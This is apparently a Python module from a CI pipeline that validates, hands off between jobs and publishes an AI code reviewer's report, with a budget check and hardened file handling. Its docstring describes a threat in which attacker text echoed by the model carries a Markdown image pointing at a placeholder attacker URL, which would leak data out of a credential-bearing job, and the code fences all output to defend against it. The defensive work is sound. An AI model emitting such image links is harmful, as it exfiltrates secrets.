"""An agent's review report: its record, its handoff between jobs, and its summary.

Decision 0100: provider- and agent-neutral. An agent adapter translates whatever its
agent produced into an ``ExecutionResult`` (or ``AgentReport`` directly); the neutral
core owns budget validation and completion classification (``evaluate_execution``),
structured execution facts on ``AgentReport`` (``usage``, ``budget``, ``coverage``,
``diagnostic``, ``budget_exhausted``, ``provider_complete``), bounding, atomic
``meta.json`` handoff persistence, and summary rendering. Everything after adapter
translation is the same for every agent and every provider.

**The summary is literal text.** A summary is public and renders Markdown, including
images, so a report that echoes attacker-supplied text could carry
`![](https://attacker/?q=...)`, fetched when the page renders, with no click: an
exfiltration channel out of a credential-bearing job (Decision 0094 rule 22). So the
report is published as literal text inside one fenced block owned here. Nothing inside a
code fence is interpreted, so no image, link or scheme in the report can cause a fetch.

That shape replaced one that scanned for fences and escaped only the lines it believed
were outside them. It was wrong twice: a fence opened inside a list item is closed by
the next unindented line, because that line cannot continue the item lazily, and the
scanner passed an image through. The fence is instead chosen **longer than the longest
run of backticks anywhere in the report**, so no line in it can close the block -- one
invariant, checkable in one line, rather than a container-aware parser. The cost is
accepted: headings are not headings and references are not links.

**The handoff is untrusted.** The job that writes it ran the model, so the job that
reads it reads it through a directory descriptor, without following links, as bounded
regular files, and treats anything unexpected as an unavailable report. The status
record is written last, after the whole report: a cancelled job can still upload what
it wrote, and a report cut off mid-write must not travel beside `complete`.
"""

from __future__ import annotations

import errno
import json
import math
import os
import pathlib
import re
import stat
from collections.abc import Iterable
from typing import NamedTuple

STATUSES = frozenset({"complete", "incomplete", "unavailable"})
COVERAGES = frozenset({"unknown", "unverified", "verified"})
BUDGET_COMPLIANCES = frozenset(
    {"compliant", "exceeded", "unknown", "unconfigured", "config_error"}
)
_SCHEMA_V2_FLAG = "schema=2"
# What a summary shows of a report.
REPORT_BYTES = 65536
# What the delivering job receives. Three UTF-8 bytes can carry one UTF-16 unit, so a
# text cut here still holds more than a comment's 60,000-unit budget, and that comment's
# own truncation notice stays true. The reader accepts at most 256 KiB.
HANDOFF_BYTES = 192 * 1024
_HANDOFF_READ_BYTES = 256 * 1024
_DIAGNOSTIC_RENDER_BYTES = 4096
_DIAGNOSTIC_META_BYTES = 16384
_MIN_FENCE = 3
_BACKTICK_RUN = re.compile(r"`+")


class ExecutionBudget(NamedTuple):
    """Configured execution budget for an agent run."""

    max_turns: int | None = None


class ExecutionUsage(NamedTuple):
    """Measured execution usage reported by a provider."""

    turns: int | None = None
    cost_usd: float | None = None
    provider_status: str | None = None


class ExecutionResult(NamedTuple):
    """Provider-neutral normalized outcome of an agent execution."""

    provider_complete: bool
    report_text: str = ""
    partial_text: str = ""
    diagnostic: str = ""
    usage: ExecutionUsage | None = None
    budget_exhausted: bool = False


class AgentReport(NamedTuple):
    """What an agent produced, as every later step needs it.

    ``status`` is ``complete`` (the agent finished and said so), ``incomplete`` (it
    produced text but did not finish) or ``unavailable`` (there is no report, and
    ``reason`` says why). ``cut`` says the text was shortened before it got here.

    A NamedTuple rather than a dataclass: the repository's test harness imports scripts
    by path without registering them in `sys.modules`, and a dataclass with postponed
    annotations resolves its module through `sys.modules` at class creation.
    """

    status: str
    text: str
    cut: bool
    reason: str = ""
    usage: ExecutionUsage | None = None
    budget: ExecutionBudget | None = None
    coverage: str = "unknown"
    diagnostic: str = ""
    budget_exhausted: bool = False
    provider_complete: bool | None = None
    budget_compliance: str = "unconfigured"


def format_usage(
    usage: ExecutionUsage | None, budget: ExecutionBudget | None = None
) -> str:
    """Render a concise human-readable usage summary from structured facts."""
    if usage is None and (budget is None or budget.max_turns is None):
        return ""
    parts: list[str] = []
    configured_turns = budget.max_turns if budget is not None else None
    if usage is not None and usage.turns is not None:
        if configured_turns is not None:
            parts.append(f"turns={usage.turns}/{configured_turns}")
        else:
            parts.append(f"turns={usage.turns}")
    elif configured_turns is not None:
        parts.append(f"configured_turns={configured_turns}")
    if usage is not None and usage.provider_status:
        parts.append(f"subtype={usage.provider_status}")
    if usage is not None and usage.cost_usd is not None:
        parts.append(f"cost_usd={usage.cost_usd:.4f}")
    if not parts:
        return ""
    return "Execution usage: " + ", ".join(parts) + "."


def _exceeded_budget(result: ExecutionResult, budget: ExecutionBudget | None) -> bool:
    if budget is None or budget.max_turns is None:
        return False
    if result.usage is None or result.usage.turns is None:
        return False
    return result.usage.turns > budget.max_turns


def _bounded_render_diagnostic(text: str) -> str:
    encoded = text.encode("utf-8")
    if len(encoded) <= _DIAGNOSTIC_RENDER_BYTES:
        return text
    truncated = encoded[:_DIAGNOSTIC_RENDER_BYTES].decode("utf-8", "ignore")
    return f"{truncated}\n[diagnostic truncated]"


def _is_valid_positive_budget(budget: ExecutionBudget | None) -> bool:
    if budget is None or budget.max_turns is None:
        return True
    return (
        isinstance(budget.max_turns, int)
        and not isinstance(budget.max_turns, bool)
        and budget.max_turns > 0
    )


def _incomplete_coverage_note(
    budget_exhausted: bool,
    budget_compliance: str,
) -> str | None:
    if budget_exhausted:
        return (
            "Coverage: unknown/unverified (execution budget exceeded; "
            "remaining scope may be unexamined)."
        )
    if budget_compliance == "unknown":
        return (
            "Coverage: unknown/unverified (execution usage is missing under a "
            "configured budget; compliance is unknown)."
        )
    if budget_compliance == "config_error":
        return (
            "Coverage: unknown/unverified (execution budget configuration is invalid)."
        )
    return None


def _empty_incomplete_report(
    result: ExecutionResult,
    budget: ExecutionBudget | None,
    budget_exhausted: bool,
    usage_line: str,
    diagnostic: str,
    budget_compliance: str,
) -> AgentReport:
    if budget_exhausted:
        body = (
            "The reviewer exhausted its execution budget before emitting a "
            "final report; coverage is unknown/unverified."
        )
        if usage_line:
            body = f"{body}\n\n{usage_line}"
        return AgentReport(
            "incomplete",
            body,
            False,
            usage=result.usage,
            budget=budget,
            coverage="unknown",
            diagnostic=diagnostic,
            budget_exhausted=True,
            provider_complete=result.provider_complete,
            budget_compliance=budget_compliance,
        )
    return unavailable(
        "The reviewer produced no final text.",
        usage=result.usage,
        budget=budget,
        diagnostic=diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=result.provider_complete,
        budget_compliance=budget_compliance,
    )


def _incomplete_report(
    result: ExecutionResult,
    budget: ExecutionBudget | None,
    budget_exhausted: bool,
    usage_line: str,
    *,
    budget_compliance: str = "unconfigured",
    config_error: str | None = None,
) -> AgentReport:
    diagnostic = result.diagnostic.strip()
    partial = result.partial_text.strip()
    report = result.report_text.strip()
    if not partial and not report and not diagnostic and not config_error:
        return _empty_incomplete_report(
            result,
            budget,
            budget_exhausted,
            usage_line,
            diagnostic,
            budget_compliance,
        )

    sections: list[str] = []
    if usage_line:
        sections.append(usage_line)
    if config_error:
        sections.append(f"Configuration error: {config_error}")
    coverage_note = _incomplete_coverage_note(budget_exhausted, budget_compliance)
    if coverage_note:
        sections.append(coverage_note)
    if diagnostic:
        sections.append(
            f"Terminal diagnostic: {_bounded_render_diagnostic(diagnostic)}"
        )
    if partial and report and partial != report:
        sections.append(f"Earlier assistant evidence (unverified):\n{partial}")
        sections.append(f"Terminal result:\n{report}")
    elif partial or report:
        sections.append(partial or report)

    return AgentReport(
        "incomplete",
        "\n\n".join(sections),
        False,
        usage=result.usage,
        budget=budget,
        coverage="unknown",
        diagnostic=diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=result.provider_complete,
        budget_compliance=budget_compliance,
    )


def _evaluate_budget_state(
    result: ExecutionResult,
    budget: ExecutionBudget | None,
    effective_config_error: str | None,
) -> tuple[bool, str, bool]:
    if effective_config_error:
        return result.budget_exhausted, "config_error", False
    if budget is None or budget.max_turns is None:
        compliance = "exceeded" if result.budget_exhausted else "unconfigured"
        complete = result.provider_complete and not result.budget_exhausted
        return result.budget_exhausted, compliance, complete
    if result.budget_exhausted or (
        result.usage is not None
        and result.usage.turns is not None
        and result.usage.turns > budget.max_turns
    ):
        return True, "exceeded", False
    if result.usage is None or result.usage.turns is None:
        return False, "unknown", False
    return False, "compliant", result.provider_complete


def evaluate_execution(
    result: ExecutionResult,
    budget: ExecutionBudget | None = None,
    *,
    config_error: str | None = None,
) -> AgentReport:
    """Apply provider-neutral execution policy to a normalized ``ExecutionResult``."""
    effective_config_error = config_error
    if not effective_config_error and not _is_valid_positive_budget(budget):
        effective_config_error = "ExecutionBudget.max_turns must be a positive integer."

    budget_exhausted, budget_compliance, complete = _evaluate_budget_state(
        result,
        budget,
        effective_config_error,
    )

    usage_line = format_usage(
        result.usage,
        None if effective_config_error else budget,
    )
    diagnostic = result.diagnostic.strip()

    if not complete:
        return _incomplete_report(
            result,
            budget,
            budget_exhausted,
            usage_line,
            budget_compliance=budget_compliance,
            config_error=effective_config_error,
        )

    if not result.report_text.strip():
        return unavailable(
            "The reviewer produced no final text.",
            usage=result.usage,
            budget=budget,
            diagnostic=diagnostic,
            budget_exhausted=False,
            provider_complete=True,
            budget_compliance=budget_compliance,
        )
    body = f"{usage_line}\n\n{result.report_text}" if usage_line else result.report_text
    return AgentReport(
        "complete",
        body,
        False,
        usage=result.usage,
        budget=budget,
        coverage="unknown",
        diagnostic=diagnostic,
        budget_exhausted=False,
        provider_complete=True,
        budget_compliance=budget_compliance,
    )


def unavailable(
    reason: str,
    *,
    usage: ExecutionUsage | None = None,
    budget: ExecutionBudget | None = None,
    diagnostic: str = "",
    budget_exhausted: bool = False,
    provider_complete: bool | None = None,
    budget_compliance: str = "unconfigured",
) -> AgentReport:
    """Return a report that says there is no report, and why."""
    return AgentReport(
        "unavailable",
        "",
        False,
        reason,
        usage=usage,
        budget=budget,
        coverage="unknown",
        diagnostic=diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=provider_complete,
        budget_compliance=budget_compliance,
    )


def for_handoff(report: AgentReport) -> AgentReport:
    """Return ``report`` cut to what the handoff carries, the cut stated.

    Stated rather than inferred from length: sanitising can shrink a text below any
    length the reader would notice (a review finding on #353).
    """
    if report.status == "unavailable":
        return AgentReport(
            "unavailable",
            "",
            False,
            report.reason,
            usage=report.usage,
            budget=report.budget,
            coverage=report.coverage,
            diagnostic=report.diagnostic,
            budget_exhausted=report.budget_exhausted,
            provider_complete=report.provider_complete,
            budget_compliance=report.budget_compliance,
        )
    encoded = report.text.encode("utf-8")
    if len(encoded) <= HANDOFF_BYTES:
        return report
    text = encoded[:HANDOFF_BYTES].decode("utf-8", "ignore")
    return AgentReport(
        report.status,
        text,
        True,
        report.reason,
        usage=report.usage,
        budget=report.budget,
        coverage=report.coverage,
        diagnostic=report.diagnostic,
        budget_exhausted=report.budget_exhausted,
        provider_complete=report.provider_complete,
        budget_compliance=report.budget_compliance,
    )


def _sanitize_meta_text(
    text: str,
    secret_patterns: Iterable[tuple[re.Pattern[str], str]] = (),
    *,
    limit: int = _DIAGNOSTIC_META_BYTES,
) -> str:
    cleaned = text
    for pattern, label in secret_patterns:
        cleaned = pattern.sub(f"[REDACTED {label}]", cleaned)
    cleaned = "".join(
        ch if (ch >= " " or ch in "\n\t") and ch != "\x7f" else " " for ch in cleaned
    )
    encoded = cleaned.encode("utf-8")
    if len(encoded) <= limit:
        return cleaned
    return encoded[:limit].decode("utf-8", "ignore")


def write_handoff(
    report: AgentReport,
    directory: pathlib.Path,
    *,
    secret_patterns: Iterable[tuple[re.Pattern[str], str]] = (),
) -> None:
    """Write ``report`` into ``directory``, created here, its status record last.

    Created exclusively and never through a link: a directory that already exists was
    not made by this step. The status is the commit record, so it is written after the
    whole report.

    Each file is written whole under a staging name and only then renamed into place,
    so a reader finds it whole or not at all. A cut report's record is two lines, and
    its first line alone is a valid record of an uncut one: written in place, an
    interruption between them was read back as a finished, uncut review (a review finding on #353).
    """
    bounded = for_handoff(report)
    status_lines = [bounded.status, _SCHEMA_V2_FLAG]
    if bounded.cut:
        status_lines.append("truncated")
    record = "\n".join(status_lines) + "\n"
    meta = {
        "schema_version": 2,
        "coverage": bounded.coverage,
        "budget_exhausted": bounded.budget_exhausted,
        "provider_complete": bounded.provider_complete,
        "budget_compliance": bounded.budget_compliance,
        "reason": _sanitize_meta_text(bounded.reason, secret_patterns),
        "diagnostic": _sanitize_meta_text(bounded.diagnostic, secret_patterns),
        "usage": (
            {
                "turns": bounded.usage.turns,
                "cost_usd": bounded.usage.cost_usd,
                "provider_status": bounded.usage.provider_status,
            }
            if bounded.usage is not None
            else None
        ),
        "budget": (
            {"max_turns": bounded.budget.max_turns}
            if bounded.budget is not None
            else None
        ),
    }
    directory.mkdir(parents=True)
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW
    for name, content in (
        ("report.txt", bounded.text),
        ("meta.json", json.dumps(meta, sort_keys=True, allow_nan=False) + "\n"),
        ("status", record),
    ):
        staged = directory / f".{name}.partial"
        descriptor = os.open(staged, flags, 0o644)
        with os.fdopen(descriptor, "w", encoding="utf-8") as stream:
            stream.write(content)
        # Atomic on one filesystem: the published name appears with all its bytes.
        os.rename(staged, directory / name)


def _read_bounded(name: str, directory: int) -> str | None:
    """Return a regular file's text, bounded, or None for anything else."""
    try:
        descriptor = os.open(
            name,
            os.O_RDONLY | os.O_NOFOLLOW | getattr(os, "O_NONBLOCK", 0),
            dir_fd=directory,
        )
    except OSError as error:
        if error.errno in (errno.ENOENT, errno.ELOOP, errno.ENOTDIR):
            return None
        raise
    try:
        if not stat.S_ISREG(os.fstat(descriptor).st_mode):
            return None
        raw = os.read(descriptor, _HANDOFF_READ_BYTES + 1)
    finally:
        os.close(descriptor)
    if len(raw) > _HANDOFF_READ_BYTES:
        return None
    try:
        return raw.decode("utf-8")
    except UnicodeDecodeError:
        # The writer writes UTF-8, so bytes that are not are a corrupted handoff, and
        # decoded with replacement they read as a finished review (a review finding on
        # #353).
        return None


def _read_handoff_files(
    directory: pathlib.Path,
) -> tuple[str | None, str | None, str | None] | None:
    try:
        descriptor = os.open(
            directory, os.O_RDONLY | getattr(os, "O_DIRECTORY", 0) | os.O_NOFOLLOW
        )
    except OSError:
        return None
    try:
        return (
            _read_bounded("status", descriptor),
            _read_bounded("report.txt", descriptor),
            _read_bounded("meta.json", descriptor),
        )
    except OSError:
        # Present but unreadable is still no report: the poster must say so rather
        # than fail before posting anything (a review finding on #353).
        return None
    finally:
        os.close(descriptor)


def _is_opt_int(value: object) -> bool:
    return value is None or (isinstance(value, int) and not isinstance(value, bool))


def _is_opt_number(value: object) -> bool:
    return value is None or (
        isinstance(value, (int, float)) and not isinstance(value, bool)
    )


def _parse_usage_dict(raw_usage: object) -> tuple[bool, ExecutionUsage | None]:
    if raw_usage is None:
        return True, None
    if not isinstance(raw_usage, dict):
        return False, None
    turns = raw_usage.get("turns")
    cost_usd = raw_usage.get("cost_usd")
    provider_status = raw_usage.get("provider_status")
    if (
        not _is_opt_int(turns)
        or (turns is not None and turns < 0)
        or not _is_opt_number(cost_usd)
        or (provider_status is not None and not isinstance(provider_status, str))
    ):
        return False, None
    parsed_cost: float | None = None
    if cost_usd is not None:
        try:
            parsed_cost = float(cost_usd)
        except OverflowError:
            return False, None
        if not math.isfinite(parsed_cost) or parsed_cost < 0:
            return False, None
    return True, ExecutionUsage(
        turns=turns,
        cost_usd=parsed_cost,
        provider_status=provider_status,
    )


def _parse_budget_dict(raw_budget: object) -> tuple[bool, ExecutionBudget | None]:
    if raw_budget is None:
        return True, None
    if not isinstance(raw_budget, dict):
        return False, None
    max_turns = raw_budget.get("max_turns")
    if not _is_opt_int(max_turns) or (max_turns is not None and max_turns <= 0):
        return False, None
    return True, ExecutionBudget(max_turns=max_turns)


def _reject_nonfinite(_constant: str) -> object:
    raise ValueError("non-finite JSON constant")


def _validate_handoff_meta_fields(
    meta: dict[str, object],
) -> tuple[str, str, str, bool, bool | None, str] | None:
    raw_coverage = meta.get("coverage", "unknown")
    raw_diagnostic = meta.get("diagnostic", "")
    raw_reason = meta.get("reason", "")
    raw_exhausted = meta.get("budget_exhausted", False)
    raw_provider_complete = meta.get("provider_complete")
    raw_compliance = meta.get("budget_compliance", "unconfigured")
    if (
        not isinstance(raw_coverage, str)
        or raw_coverage not in COVERAGES
        or raw_coverage == "verified"
        or not isinstance(raw_diagnostic, str)
        or not isinstance(raw_reason, str)
        or not isinstance(raw_exhausted, bool)
        or (
            raw_provider_complete is not None
            and not isinstance(raw_provider_complete, bool)
        )
        or not isinstance(raw_compliance, str)
        or raw_compliance not in BUDGET_COMPLIANCES
    ):
        return None
    return (
        raw_coverage,
        raw_diagnostic,
        raw_reason,
        raw_exhausted,
        raw_provider_complete,
        raw_compliance,
    )


def _parse_handoff_meta(
    meta_raw: str | None,
) -> (
    tuple[
        str,
        ExecutionUsage | None,
        ExecutionBudget | None,
        str,
        bool,
        bool | None,
        str,
        str,
    ]
    | None
):
    if meta_raw is None:
        return "unknown", None, None, "", False, None, "unconfigured", ""
    try:
        meta = json.loads(meta_raw, parse_constant=_reject_nonfinite)
    except ValueError:
        return None
    if not isinstance(meta, dict):
        return None
    schema_version = meta.get("schema_version")
    if schema_version is not None and schema_version != 2:
        return None
    fields = _validate_handoff_meta_fields(meta)
    if fields is None:
        return None
    (
        raw_coverage,
        raw_diagnostic,
        raw_reason,
        raw_exhausted,
        raw_provider_complete,
        raw_compliance,
    ) = fields
    usage_ok, usage = _parse_usage_dict(meta.get("usage"))
    budget_ok, budget = _parse_budget_dict(meta.get("budget"))
    if not usage_ok or not budget_ok:
        return None
    return (
        raw_coverage,
        usage,
        budget,
        raw_diagnostic,
        raw_exhausted,
        raw_provider_complete,
        raw_compliance,
        raw_reason,
    )


def _has_contradictory_complete_meta(
    usage: ExecutionUsage | None,
    budget: ExecutionBudget | None,
    budget_exhausted: bool,
    provider_complete: bool | None,
    budget_compliance: str,
) -> bool:
    if budget_exhausted or provider_complete is False:
        return True
    if budget_compliance in ("exceeded", "unknown", "config_error"):
        return True
    if budget is not None and budget.max_turns is not None:
        if usage is None or usage.turns is None or usage.turns > budget.max_turns:
            return True
    return False


def _parse_handoff_status(
    status: str | None,
    text: str | None,
) -> tuple[str, list[str]] | None:
    # The status record: its first line, then optional `schema=2` and `truncated`.
    lines = [] if status is None else status.split("\n")
    flags = [line for line in lines[1:] if line]
    if (
        text is None
        or not lines
        or lines[0] not in STATUSES
        or any(flag not in (_SCHEMA_V2_FLAG, "truncated") for flag in flags)
    ):
        return None
    return lines[0], flags


def read_handoff(directory: pathlib.Path) -> AgentReport:
    """Return the handed-over report, or an unavailable one for anything odd.

    A missing directory is the normal case of a reviewing job that ended before it
    handed anything over, so it is a report that says so rather than an error.
    """
    missing = unavailable("The review finished, but its report is unavailable.")
    files = _read_handoff_files(directory)
    if files is None:
        return missing
    status, text, meta_raw = files
    parsed_status = _parse_handoff_status(status, text)
    if parsed_status is None:
        return missing
    report_status, flags = parsed_status
    if _SCHEMA_V2_FLAG in flags and meta_raw is None:
        return unavailable(
            "The review finished, but its required handoff metadata is missing."
        )
    parsed_meta = _parse_handoff_meta(meta_raw)
    if parsed_meta is None:
        return unavailable(
            "The review finished, but its handoff metadata is invalid or unreadable."
        )
    (
        coverage,
        usage,
        budget,
        diagnostic,
        budget_exhausted,
        provider_complete,
        budget_compliance,
        reason,
    ) = parsed_meta
    if report_status == "unavailable":
        return unavailable(
            reason or "The review finished, but its report is unavailable.",
            usage=usage,
            budget=budget,
            diagnostic=diagnostic,
            budget_exhausted=budget_exhausted,
            provider_complete=provider_complete,
            budget_compliance=budget_compliance,
        )
    if (
        report_status == "complete"
        and meta_raw is not None
        and _has_contradictory_complete_meta(
            usage, budget, budget_exhausted, provider_complete, budget_compliance
        )
    ):
        return unavailable(
            "The review handoff contained contradictory or unverified metadata."
        )
    if text is None:
        return missing
    return AgentReport(
        report_status,
        text,
        "truncated" in flags,
        usage=usage,
        budget=budget,
        coverage=coverage,
        diagnostic=diagnostic,
        budget_exhausted=budget_exhausted,
        provider_complete=provider_complete,
        budget_compliance=budget_compliance,
    )


def enclosing_fence(text: str) -> str:
    """Return a backtick fence no line of ``text`` can close.

    CommonMark closes a fenced block at a line whose first non-space run is the same
    character and **at least as long** as the opening one. A fence longer than the
    longest run of backticks anywhere in ``text`` therefore has no possible closing
    line, whatever containers -- lists, blockquotes -- the text puts around it.
    """
    longest = max((len(run) for run in _BACKTICK_RUN.findall(text)), default=0)
    return "`" * max(_MIN_FENCE, longest + 1)


def neutralise(text: str) -> str:
    """Return ``text`` as literal content of a fenced block nothing can escape."""
    fence = enclosing_fence(text)
    # `text` as the info string, so a renderer applies no syntax highlighting and, more
    # to the point, treats the content as data rather than as a language it knows.
    return f"{fence}text\n{text}\n{fence}"


def is_over_budget_provider_success(report: AgentReport) -> bool:
    """Return whether ``report`` is a provider-declared success rejected by budget."""
    if report.provider_complete is not True:
        return False
    return (
        report.budget_exhausted
        or report.budget_compliance == "exceeded"
        or (
            report.usage is not None
            and report.usage.turns is not None
            and report.budget is not None
            and report.budget.max_turns is not None
            and report.usage.turns > report.budget.max_turns
        )
    )


def render_summary(report: AgentReport, *, reviewer: str) -> str:
    """Return the summary a reader sees for ``report``, from ``reviewer``."""
    if report.status == "unavailable":
        return f"## Review report unavailable\n\n{report.reason}\n"
    text = report.text
    # Truncated *before* the block is built, so the cut can never land inside the
    # closing fence and leave the rest of the summary inside an unterminated block.
    encoded = text.encode("utf-8")
    if len(encoded) > REPORT_BYTES:
        text = encoded[:REPORT_BYTES].decode("utf-8", "ignore")
        text += f"\n\n[report truncated at {REPORT_BYTES} bytes]"
    if report.status != "complete":
        if is_over_budget_provider_success(report):
            return (
                "## Review incomplete\n\n"
                "The reviewer declared a successful result, but the execution did not\n"
                "meet the configured execution budget and is not admissible as a\n"
                "complete review. Coverage is unknown/unverified unless independently\n"
                "established; treat the output below as advisory evidence only.\n\n"
                f"{neutralise(text)}\n"
            )
        if report.provider_complete is True:
            return (
                "## Review incomplete\n\n"
                "The reviewer declared a successful result, but budget compliance\n"
                "could not be verified (unknown or invalid budget configuration),\n"
                "so the execution is not admissible as a complete review. Coverage\n"
                "is unknown/unverified unless independently established; treat the\n"
                "output below as advisory evidence only.\n\n"
                f"{neutralise(text)}\n"
            )
        # The text is still shown -- it is the only evidence of what the run did -- but
        # never under a heading that calls it the review. A diagnostic and a report are
        # both non-empty strings, so the heading is the only thing that distinguishes
        # them for the reader.
        return (
            "## Review incomplete\n\n"
            "The reviewer did not finish: its execution ended without a successful\n"
            "result. What follows is the last text it produced, which may be a\n"
            "diagnostic or partial narration rather than findings. Treat the change as\n"
            "not reviewed.\n\n"
            f"{neutralise(text)}\n"
        )
    return (
        f"## {reviewer} review report\n\n"
        "Published by the repository, not by the reviewer's own integration. The report\n"
        "is shown as literal text: a summary is public and renders Markdown, so an image\n"
        "in reviewer output would be fetched at render time.\n\n"
        f"{neutralise(text)}\n"
    )
